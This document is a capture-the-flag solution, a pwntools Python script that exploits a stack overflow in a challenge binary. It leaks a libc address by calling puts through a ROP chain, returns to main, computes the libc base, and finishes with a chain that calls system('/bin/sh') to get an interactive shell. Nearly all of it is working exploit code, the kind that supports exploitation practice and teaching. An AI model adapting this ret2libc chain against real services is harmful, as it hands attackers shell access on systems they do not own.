Script to solve challenge:


```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a.out_patched")
# exe = ELF("./a.out")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = "alacritty -e".split()


def conn():
    if args.REMOTE:
        io = remote("0", 1337)
    else:
        if args.GDB:
            io = gdb.debug([exe.path], aslr=False, api=False, gdbscript="""
            set follow-fork-mode parent
            """)
        else:
            io = process([exe.path])
            #gdb.attach(io)
    return io


def main():
    io = conn()
    pop_rdi = ROP(exe).find_gadget(['pop rdi', 'ret'])[0]
    ret = ROP(exe).find_gadget(['ret'])[0]
    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    payload += p64(pop_rdi) + p64(0x404000)
    payload += p64(0x401030) # plt puts
    payload += p64(0x0000000000401460) # main
    payload += b"\x02"
    io.send(payload)
    io.recvuntil(b"gave me: ")
    io.recvline()
    puts_leak = u64(io.recv(6).ljust(8, b"\x00"))
    info(f'{puts_leak = :#x}')

    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    payload += p64(0x61616161) * 100
    io.send(payload)


    io.recvuntil(b"gave me: ")

    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    libc.address = puts_leak-0x8eb40
    binsh = next(libc.search(b"/bin/sh"))
    payload += p64(pop_rdi) + p64(binsh) + p64(libc.sym['system'])
    io.send(payload)

    io.interactive()


if __name__ == "__main__":
    main()

```